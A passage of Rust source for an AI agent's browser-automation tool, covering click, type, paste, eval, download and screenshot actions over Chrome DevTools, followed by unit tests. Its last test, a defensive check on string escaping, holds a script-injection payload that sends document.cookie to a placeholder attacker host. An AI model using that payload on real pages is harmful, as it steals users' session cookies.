                        .filter(|e| e.event == "network_failed" || e.event == "network_http_error")
                        .count();
                    let has_dialog = h.has_pending_dialog(&session.target_id);
                    if js_errors > 0 || net_errors > 0 || has_dialog {
                        let mut notes = Vec::new();
                        if js_errors > 0 {
                            notes.push(format!("{js_errors} JS/console error(s)"));
                        }
                        if net_errors > 0 {
                            notes.push(format!("{net_errors} failed/4xx+ request(s)"));
                        }
                        if has_dialog {
                            notes.push("JS dialog open".to_string());
                        }
                        let _ = write!(
                            out,
                            "\nObserved during navigation: {} (inspect with browser:console / browser:network / browser:dialog)",
                            notes.join(", ")
                        );
                    }
                }
                Ok(out)
            }

            BrowserAction::Read => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let text = if has_target {
                    let target = ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "read",
                    )?;
                    session
                        .read_target_text(target, Duration::from_secs(wait_secs))
                        .await?
                } else {
                    session.read_page_text().await?
                };
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", text.trim()))
            }

            BrowserAction::Click => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "click",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .click_target(target, Duration::from_secs(wait_secs))
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                Ok(format!("Clicked {desc}. Current URL: {url}"))
            }

            BrowserAction::Hover => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "hover",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .hover_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Hovered over {desc}."))
            }

            BrowserAction::Type => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "type",
                )?;
                let desc = target.display();
                let text = args
                    .text
                    .as_deref()
                    .context("'text' is required for browser:type")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .type_target(target, text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Typed {} chars into {desc}.", text.chars().count()))
            }

            BrowserAction::Paste => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "paste",
                )?;
                let desc = target.display();
                let (text, label) = match (args.text, args.source) {
                    (Some(t), Some(_)) => (
                        t,
                        " [note: 'source' was ignored because 'text' was provided]",
                    ),
                    (Some(t), None) => (t, ""),
                    (None, Some(PasteSource::WorkspaceSnapshot)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(false),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot)")
                    }
                    (None, Some(PasteSource::WorkspaceSnapshotTree)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(true),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot tree)")
                    }
                    (None, None | Some(PasteSource::Clipboard)) => {
                        let clip = tokio::task::spawn_blocking(
                            crate::attachments::read_text_from_clipboard,
                        )
                        .await
                        .map_err(|e| anyhow::anyhow!("Clipboard task panicked: {e}"))??;
                        (clip, " from clipboard")
                    }
                };
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let contenteditable = session
                    .paste_target(target, &text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                if contenteditable {
                    Ok(format!(
                        "Pasted {} chars{label} into contenteditable {desc} (verify the editor accepted it).",
                        text.chars().count()
                    ))
                } else {
                    Ok(format!(
                        "Pasted {} chars{label} into {desc}.",
                        text.chars().count()
                    ))
                }
            }

            BrowserAction::Key => {
                let key = args
                    .key
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'key' is required for browser:key")?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let target = if has_target {
                    Some(ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "key",
                    )?)
                } else {
                    None
                };
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .press_key(key, target, Duration::from_secs(wait_secs))
                    .await?;
                match target {
                    Some(t) => Ok(format!("Pressed key '{key}' on {}.", t.display())),
                    None => Ok(format!("Pressed key '{key}'.")),
                }
            }

            BrowserAction::WaitFor => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "wait_for",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .wait_for_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Element {desc} is present."))
            }

            BrowserAction::Eval => {
                let script = args
                    .script
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'script' is required for browser:eval")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let result = session.evaluate(script).await?;
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Extract => {
                sleep(human_delay(200, 600)).await;
                let selector = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'selector' is required for browser:extract")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let source = session.get_outer_html().await?;
                let result = extract_from_html(&source, selector)?;
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Find => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let elements = session
                    .list_interactive_elements(30, args.text.as_deref(), args.scope.as_deref())
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "count": elements.len(),
                    "elements": elements
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Locate => {
                sleep(human_delay(200, 600)).await;
                let desc = args
                    .description
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'description' is required for browser:locate")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let candidates = session
                    .locate_elements(desc, args.scope.as_deref(), 8)
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "description": desc,
                    "count": candidates.len(),
                    "candidates": candidates
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Remove => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "remove",
                )?;
                let ancestors = args.ancestors.unwrap_or(0);
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .remove_target(target, ancestors, args.all, Duration::from_secs(wait_secs))
                    .await
            }

            BrowserAction::Download => {
                let raw_url = args
                    .url
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'url' is required for browser:download")?;

                let parsed =
                    Url::parse(raw_url).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

                // Resolve output path.
                let out_path: PathBuf = match args
                    .path
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    Some(rel) => ctx.resolve_new_path(rel)?,
                    None => std::env::temp_dir().join(derive_filename(&parsed)),
                };

                let (final_url, content_type, bytes) = download_url_to_file(
                    raw_url,
                    &out_path,
                    ctx.config.app.http_allow_private,
                    &ctx.config.app.http_allowed_cidrs,
                )
                .await?;

                let path_display = out_path.display().to_string();
                Ok(format!(
                    "Downloaded {path_display} ({} bytes, {content_type})\nSource: {final_url}",
                    bytes
                ))
            }

            BrowserAction::Screenshot => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());
                let png = session.screenshot(sel, args.full_page).await?;

                // Screenshots are never persisted to the workspace. They are written
                // to a throwaway temp carrier that the engine imports into the
                // ephemeral image-staging area as an attachment for the next prompt
                // (and then discards), so nothing durable is left behind.
                let out_path = std::env::temp_dir().join(format!(
                    "archon-screenshot-{}.png",
                    chrono::Local::now().format("%Y%m%d_%H%M%S_%3f")
                ));
                std::fs::write(&out_path, &png).with_context(|| {
                    format!("Failed to write screenshot to {}", out_path.display())
                })?;

                Ok(format!(
                    "Saved screenshot ({} bytes) to {}\nStaged as image attachment for the next prompt.",
                    png.len(),
                    out_path.display()
                ))
            }

            BrowserAction::Snapshot => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let tree = session.snapshot_ax_tree().await?;
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", tree.trim_end()))
            }

            BrowserAction::Events => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_events();
                    return Ok("Cleared browser event log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else if let Some(sel) = tab_sel.filter(|s| !s.trim().is_empty()) {
                    let pages = list_page_targets(cdp_port).await?;
                    Some(resolve_page_target(&pages, Some(sel))?.id.clone())
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let (events, latest_seq) = hub.query_events(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    args.since,
                    limit,
                );
                let result = serde_json::json!({
                    "latest_seq": latest_seq,
                    "count": events.len(),
                    "events": events,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Console => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_console();
                    return Ok("Cleared captured browser console log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let entries = hub.query_console(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    limit,
                );
                let result = serde_json::json!({
                    "target_id": target_filter,
                    "count": entries.len(),
                    "entries": entries,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Network => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_network();
                    return Ok("Cleared captured browser network log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let (requests, in_flight_count) = hub.query_network(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    limit,
                );
                let result = serde_json::json!({
                    "target_id": target_filter,
                    "in_flight_count": in_flight_count,
                    "count": requests.len(),
                    "requests": requests,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::WaitIdle => {
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let hub = reg.ensure_hub(cdp_port).await?;
                let idle_ms = args.idle_ms.unwrap_or(DEFAULT_IDLE_MS).clamp(50, 10_000);
                let report = hub
                    .wait_for_idle(
                        &session.target_id,
                        Duration::from_millis(idle_ms),
                        Duration::from_secs(wait_secs),
                    )
                    .await;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "report": report,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Dialog => {
                let hub = reg.ensure_hub(cdp_port).await?;
                let target_filter = if let Some(sel) = tab_sel.filter(|s| !s.trim().is_empty()) {
                    let pages = list_page_targets(cdp_port).await?;
                    Some(resolve_page_target(&pages, Some(sel))?.id.clone())
                } else {
                    None
                };
                let action = args.dialog_action.unwrap_or(DialogAction::Status);
                match action {
                    DialogAction::Status => {
                        let result = serde_json::json!({
                            "policy": hub.dialog_policy(),
                            "pending_dialogs": hub.pending_dialogs(),
                        });
                        Ok(serde_json::to_string_pretty(&result)?)
                    }
                    DialogAction::Accept => {
                        hub.handle_dialog(target_filter.as_deref(), true, args.text.as_deref())
                            .await
                    }
                    DialogAction::Dismiss => {
                        hub.handle_dialog(target_filter.as_deref(), false, None)
                            .await
                    }
                    DialogAction::AutoAccept => {
                        hub.set_dialog_policy(DialogPolicy::AutoAccept);
                        let mut msg = "Dialog policy set to auto_accept.".to_string();
                        if !hub.pending_dialogs().is_empty()
                            && let Ok(handled) = hub
                                .handle_dialog(target_filter.as_deref(), true, args.text.as_deref())
                                .await
                        {
                            let _ = write!(msg, "\n{handled}");
                        }
                        Ok(msg)
                    }
                    DialogAction::AutoDismiss => {
                        hub.set_dialog_policy(DialogPolicy::AutoDismiss);
                        let mut msg = "Dialog policy set to auto_dismiss.".to_string();
                        if !hub.pending_dialogs().is_empty()
                            && let Ok(handled) = hub
                                .handle_dialog(target_filter.as_deref(), false, None)
                                .await
                        {
                            let _ = write!(msg, "\n{handled}");
                        }
                        Ok(msg)
                    }
                    DialogAction::Manual => {
                        hub.set_dialog_policy(DialogPolicy::Manual);
                        Ok("Dialog policy set to manual.".into())
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn has_return_statement_negative_cases() {
        assert!(!has_return_statement(
            "document.querySelector('.return-btn')"
        ));
        assert!(!has_return_statement("let returnCount = 0;"));
        assert!(!has_return_statement("el.setAttribute('data-return', '1')"));
    }

    #[test]
    fn has_return_statement_positive_cases() {
        assert!(has_return_statement("return 42;"));
        assert!(has_return_statement("return 42"));
        assert!(has_return_statement("let x = 1; return x;"));
        assert!(has_return_statement("{ return 'a'; }"));
        assert!(has_return_statement("if (x) return y; else return z;"));
    }

    #[test]
    fn has_return_statement_ignores_callback_return() {
        assert!(!has_return_statement(
            "[1,2,3].map(function (x) { return x; }).length"
        ));
        assert!(!has_return_statement(
            "[1,2,3].forEach(function (x) { return; })"
        ));
        assert!(!has_return_statement(
            "JSON.stringify({ fn: function () { return 1; } })"
        ));
    }

    #[test]
    fn has_return_statement_ignores_string_and_comment_return() {
        assert!(!has_return_statement("JSON.stringify({ s: 'return 1' })"));
        assert!(!has_return_statement("// return 1\ndocument.title"));
        assert!(!has_return_statement("/* return 1 */\ndocument.title"));
    }

    #[test]
    fn has_return_statement_allows_top_level_return_after_block() {
        // The second `return` is top-level (depth 0); the first is inside the
        // block and is correctly ignored.
        assert!(has_return_statement("if (x) { return 1; } return 2;"));
    }

    #[test]
    fn extract_from_html_pulls_text_and_attrs() {
        let html =
            r#"<html><body><article class="post" id="a1"><h2>Title A</h2></article></body></html>"#;
        let out = extract_from_html(html, "article.post h2").unwrap();
        let items = out["items"].as_array().expect("items array");
        assert_eq!(items.len(), 1);
        assert_eq!(items[0]["text"], "Title A");
        assert_eq!(out["count"], 1);
        assert_eq!(out["truncated"], false);
    }

    #[test]
    fn extract_from_html_follows_descendant_anchor_href() {
        let html = r#"<ul><li data-id="7"><a href="/doc/7">Read</a></li></ul>"#;
        let out = extract_from_html(html, "li").unwrap();
        let item = &out["items"][0];
        assert_eq!(item["attrs"]["data-id"], "7");
        assert_eq!(item["href"], "/doc/7");
        assert_eq!(item["text"], "Read");
    }

    #[test]
    fn extract_from_html_prefers_own_href() {
        let html = r#"<a class="link" href="/self">link <a href="/child">nested</a></a>"#;
        let out = extract_from_html(html, "a.link").unwrap();
        assert_eq!(out["items"][0]["href"], "/self");
    }

    #[test]
    fn extract_from_html_invalid_selector_errors() {
        // A leading combinator (no left-hand compound) is invalid CSS.
        assert!(extract_from_html("<html></html>", "> div").is_err());
    }

    #[test]
    fn extract_from_html_truncates_over_max() {
        let html = format!(
            "<ul>{}</ul>",
            std::iter::repeat_n("<li>x</li>", 220).collect::<String>()
        );
        let out = extract_from_html(&html, "li").unwrap();
        assert_eq!(out["count"], 200);
        assert_eq!(out["truncated"], true);
    }

    #[test]
    fn browser_args_deserialization() {
        let json = r#"{"action":"goto","url":"https://example.com","wait_secs":5}"#;
        let args: BrowserArgs = serde_json::from_str(json).unwrap();
        assert!(matches!(args.action, BrowserAction::Goto));
        assert_eq!(args.url.as_deref(), Some("https://example.com"));
        assert_eq!(args.wait_secs, Some(5));
    }

    #[test]
    fn browser_args_defaults() {
        let json = r#"{"action":"status"}"#;
        let args: BrowserArgs = serde_json::from_str(json).unwrap();
        assert!(matches!(args.action, BrowserAction::Status));
        assert_eq!(args.url, None);
        assert!(args.clear, "clear should default to true");
    }

    #[test]
    fn browser_args_find_action() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"find"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Find));
    }

    #[test]
    fn browser_args_screenshot_path_extraction() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"screenshot"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Screenshot));

        // `attach` is no longer a parameter — screenshots are always staged as an
        // attachment. Legacy payloads that still send it must deserialize cleanly.
        let legacy: BrowserArgs =
            serde_json::from_str(r#"{"action":"screenshot","attach":true}"#).unwrap();
        assert!(matches!(legacy.action, BrowserAction::Screenshot));

        let out = "Saved screenshot (4096 bytes) to /tmp/archon-screenshot-1.png\nStaged as image attachment for the next prompt.";
        assert_eq!(
            extract_screenshot_path(out),
            Some(PathBuf::from("/tmp/archon-screenshot-1.png"))
        );
        assert_eq!(extract_screenshot_path("unrelated output"), None);
    }

    #[test]
    fn browser_args_tabs_and_capture_actions() {
        let tabs: BrowserArgs = serde_json::from_str(r#"{"action":"tabs"}"#).unwrap();
        assert!(matches!(tabs.action, BrowserAction::Tabs));

        let cap_default: BrowserArgs = serde_json::from_str(r#"{"action":"capture"}"#).unwrap();
        assert!(matches!(cap_default.action, BrowserAction::Capture));
        assert!(cap_default.mode.is_none());
        assert!(cap_default.tab_id.is_none());

        let cap_opts: BrowserArgs =
            serde_json::from_str(r#"{"action":"capture","mode":"selection","tab_id":"1"}"#)
                .unwrap();
        assert!(matches!(cap_opts.action, BrowserAction::Capture));
        assert_eq!(cap_opts.mode, Some(CaptureMode::Selection));
        assert_eq!(cap_opts.tab_id.as_deref(), Some("1"));
    }

    #[test]
    fn resolve_page_target_handles_default_index_and_id() {
        let pages = vec![
            PageTarget {
                id: "AAAA1111".into(),
                title: "First".into(),
                url: "https://a.example".into(),
                ws_url: "ws://127.0.0.1:9222/devtools/page/AAAA1111".into(),
            },
            PageTarget {
                id: "BBBB2222".into(),
                title: "Second".into(),
                url: "https://b.example".into(),
                ws_url: "ws://127.0.0.1:9222/devtools/page/BBBB2222".into(),
            },
        ];

        assert_eq!(resolve_page_target(&pages, None).unwrap().id, "AAAA1111");
        assert_eq!(
            resolve_page_target(&pages, Some("1")).unwrap().id,
            "BBBB2222"
        );
        assert_eq!(
            resolve_page_target(&pages, Some("BBBB")).unwrap().id,
            "BBBB2222"
        );
        assert!(resolve_page_target(&pages, Some("5")).is_err());
        assert!(resolve_page_target(&pages, Some("NOPE")).is_err());
        assert!(resolve_page_target(&[], None).is_err());
    }

    #[test]
    fn binary_content_type_detection() {
        assert!(is_binary_content_type("image/png"));
        assert!(is_binary_content_type("application/pdf; charset=binary"));
        assert!(is_binary_content_type("application/octet-stream"));
        assert!(is_binary_content_type("audio/mpeg"));
        assert!(is_binary_content_type("video/mp4"));
        assert!(is_binary_content_type("font/woff2"));
        assert!(!is_binary_content_type("text/html; charset=utf-8"));
        assert!(!is_binary_content_type("text/plain"));
        assert!(!is_binary_content_type("application/json"));
        assert!(!is_binary_content_type(""));
    }

    #[test]
    fn extract_clean_article_prefers_article_and_strips_boilerplate() {
        let html = r#"
            <html>
              <body>
                <header><nav><a href="/">Home</a><a href="/about">About</a></nav></header>
                <aside>Subscribe to our newsletter!</aside>
                <main>
                  <article>
                    <h1>Rust Async Internals</h1>
                    <p>Futures in Rust are lazy state machines polled by an executor.</p>
                    <script>console.log("ignore me");</script>
                    <p aria-hidden="true">Hidden screen-reader noise</p>
                    <p>Pinning guarantees self-referential futures do not move in memory.</p>
                  </article>
                </main>
                <footer>Copyright 2026</footer>
              </body>
            </html>
        "#;

        let cleaned = extract_clean_article(html);
        assert!(cleaned.contains("Rust Async Internals"), "{cleaned}");
        assert!(
            cleaned.contains("Futures in Rust are lazy state machines"),
            "{cleaned}"
        );
        assert!(
            cleaned.contains("Pinning guarantees self-referential futures"),
            "{cleaned}"
        );
        assert!(
            !cleaned.contains("Subscribe to our newsletter"),
            "{cleaned}"
        );
        assert!(!cleaned.contains("Copyright 2026"), "{cleaned}");
        assert!(!cleaned.contains("ignore me"), "{cleaned}");
        assert!(!cleaned.contains("Hidden screen-reader noise"), "{cleaned}");
    }

    #[test]
    fn browser_args_paste_action() {
        let with_text: BrowserArgs =
            serde_json::from_str(r##"{"action":"paste","selector":"#inp","text":"hello"}"##)
                .unwrap();
        assert!(matches!(with_text.action, BrowserAction::Paste));
        assert_eq!(with_text.text.as_deref(), Some("hello"));
        assert!(with_text.source.is_none());
        assert!(with_text.clear);

        let from_clip: BrowserArgs =
            serde_json::from_str(r##"{"action":"paste","selector":"#inp","clear":false}"##)
                .unwrap();
        assert!(matches!(from_clip.action, BrowserAction::Paste));
        assert_eq!(from_clip.text, None);
        assert!(from_clip.source.is_none());
        assert!(!from_clip.clear);

        let from_snap: BrowserArgs = serde_json::from_str(
            r##"{"action":"paste","selector":"#inp","source":"workspace_snapshot"}"##,
        )
        .unwrap();
        assert!(matches!(from_snap.action, BrowserAction::Paste));
        assert!(matches!(
            from_snap.source,
            Some(PasteSource::WorkspaceSnapshot)
        ));

        let from_tree: BrowserArgs = serde_json::from_str(
            r##"{"action":"paste","selector":"#inp","source":"workspace_snapshot_tree"}"##,
        )
        .unwrap();
        assert!(matches!(from_tree.action, BrowserAction::Paste));
        assert!(matches!(
            from_tree.source,
            Some(PasteSource::WorkspaceSnapshotTree)
        ));
    }

    #[test]
    fn browser_args_new_actions_and_params() {
        let hover: BrowserArgs =
            serde_json::from_str(r#"{"action":"hover","label":"Open menu","scope":".card"}"#)
                .unwrap();
        assert!(matches!(hover.action, BrowserAction::Hover));
        assert_eq!(hover.label.as_deref(), Some("Open menu"));
        assert_eq!(hover.scope.as_deref(), Some(".card"));

        let key: BrowserArgs =
            serde_json::from_str(r##"{"action":"key","key":"Escape","selector":"#modal"}"##)
                .unwrap();
        assert!(matches!(key.action, BrowserAction::Key));
        assert_eq!(key.key.as_deref(), Some("Escape"));
        assert_eq!(key.selector.as_deref(), Some("#modal"));

        let wait_for: BrowserArgs =
            serde_json::from_str(r#"{"action":"wait_for","label":"Hide ad","wait_secs":3}"#)
                .unwrap();
        assert!(matches!(wait_for.action, BrowserAction::WaitFor));
        assert_eq!(wait_for.label.as_deref(), Some("Hide ad"));
        assert_eq!(wait_for.wait_secs, Some(3));

        let locate: BrowserArgs = serde_json::from_str(
            r#"{"action":"locate","description":"close dismiss ad","scope":"shreddit-ad-post"}"#,
        )
        .unwrap();
        assert!(matches!(locate.action, BrowserAction::Locate));
        assert_eq!(locate.description.as_deref(), Some("close dismiss ad"));
        assert_eq!(locate.scope.as_deref(), Some("shreddit-ad-post"));

        let remove: BrowserArgs = serde_json::from_str(
            r#"{"action":"remove","label":"Promoted","ancestors":2,"all":true}"#,
        )
        .unwrap();
        assert!(matches!(remove.action, BrowserAction::Remove));
        assert_eq!(remove.label.as_deref(), Some("Promoted"));
        assert_eq!(remove.ancestors, Some(2));
        assert!(remove.all);

        let find_filtered: BrowserArgs =
            serde_json::from_str(r#"{"action":"find","text":"close","scope":".ad-card"}"#).unwrap();
        assert!(matches!(find_filtered.action, BrowserAction::Find));
        assert_eq!(find_filtered.text.as_deref(), Some("close"));
        assert_eq!(find_filtered.scope.as_deref(), Some(".ad-card"));
    }

    #[test]
    fn key_event_spec_maps_named_and_char_keys() {
        let esc = key_event_spec("Escape");
        assert_eq!(esc.key, "Escape");
        assert_eq!(esc.code, "Escape");
        assert_eq!(esc.vk, 27);
        assert_eq!(esc.text, None);

        let enter = key_event_spec("enter");
        assert_eq!(enter.key, "Enter");
        assert_eq!(enter.vk, 13);
        assert_eq!(enter.text.as_deref(), Some("\r"));

        let space = key_event_spec("Space");
        assert_eq!(space.key, " ");
        assert_eq!(space.code, "Space");
        assert_eq!(space.vk, 32);
        assert_eq!(space.text.as_deref(), Some(" "));

        let down = key_event_spec("ArrowDown");
        assert_eq!(down.key, "ArrowDown");
        assert_eq!(down.vk, 40);

        let ch = key_event_spec("a");
        assert_eq!(ch.key, "a");
        assert_eq!(ch.code, "KeyA");
        assert_eq!(ch.vk, 'A' as u32);
        assert_eq!(ch.text.as_deref(), Some("a"));
    }

    #[test]
    fn element_target_from_args_prefers_selector_then_label() {
        let sel = ElementTarget::from_args(Some("#id"), Some("Lbl"), Some(".sc"), "click").unwrap();
        assert!(matches!(
            sel,
            ElementTarget::Selector {
                selector: "#id",
                scope: Some(".sc")
            }
        ));

        let lbl = ElementTarget::from_args(None, Some("Close"), Some(".ad"), "click").unwrap();
        assert!(matches!(
            lbl,
            ElementTarget::Label {
                label: "Close",
                scope: Some(".ad")
            }
        ));

        assert!(ElementTarget::from_args(None, Some("  "), None, "click").is_err());
    }

    #[test]
    fn positional_keys_cover_new_subactions() {
        let mut map = serde_json::Map::new();
        assert_eq!(Tool::positional_keys("remove", &map), &["action"]);

        map.insert("action".into(), serde_json::json!("locate"));
        assert_eq!(Tool::positional_keys("x", &map), &["description", "scope"]);

        map.insert("action".into(), serde_json::json!("find"));
        assert_eq!(Tool::positional_keys("x", &map), &["text", "scope"]);

        map.insert("action".into(), serde_json::json!("key"));
        assert_eq!(Tool::positional_keys("x", &map), &["key", "selector"]);

        map.insert("action".into(), serde_json::json!("remove"));
        assert_eq!(Tool::positional_keys("x", &map), &["selector"]);
    }

    // ── selector-error diagnostic formatting tests ─────────────────────────

    #[test]
    fn format_selector_error_distinguishes_invalid_and_missing() {
        let menu: Vec<serde_json::Value> = serde_json::from_str(
            r#"[{"tag":"input","name":"btnK","suggested_selector":"input[name=\"btnK\"]","text":"Google Search"}]"#,
        )
        .unwrap();

        let invalid = format_selector_error(
            "input[value=Google Search]",
            true,
            Some("SyntaxError: 'input[value=Google Search]' is not a valid selector"),
            None,
            Some(menu.as_slice()),
        );
        assert!(invalid.contains("Invalid CSS selector 'input[value=Google Search]'"));
        assert!(invalid.contains("is not a valid selector"));
        assert!(invalid.contains("suggested_selector"));
        assert!(invalid.contains("btnK"));
        assert!(!invalid.contains("not found within"));

        let missing = format_selector_error(
            "button.kg-lcl",
            false,
            None,
            Some(10),
            Some(menu.as_slice()),
        );
        assert!(missing.contains("Element 'button.kg-lcl' not found within 10s"));
        assert!(!missing.contains("Invalid CSS selector"));
        assert!(missing.contains("Available interactive elements"));
    }

    #[test]
    fn format_selector_error_degrades_when_menu_unavailable() {
        let msg = format_selector_error(".x", true, None, None, None);
        assert!(msg.contains("Invalid CSS selector"));
        assert!(msg.contains("unable to enumerate"));
    }

    // ── js_str escaping tests ──────────────────────────────────────────────

    #[test]
    fn js_str_escapes_double_quotes() {
        assert_eq!(js_str("say \"hi\""), "\"say \\\"hi\\\"\"");
    }

    #[test]
    fn js_str_escapes_backslash() {
        assert_eq!(js_str(r"C:\path"), "\"C:\\\\path\"");
    }

    #[test]
    fn js_str_escapes_newline() {
        assert_eq!(js_str("a\nb"), "\"a\\nb\"");
    }

    #[test]
    fn js_str_round_trips_injection_payload() {
        let malicious = r#"'); fetch('https://evil/?c='+document.cookie);//"#;
        let encoded = js_str(malicious);
        // Must be a single valid JSON string literal.
        let decoded: &str = serde_json::from_str(&encoded).unwrap();
        assert_eq!(decoded, malicious);
        // No unescaped single-quote followed by `)` (the old break-out vector).
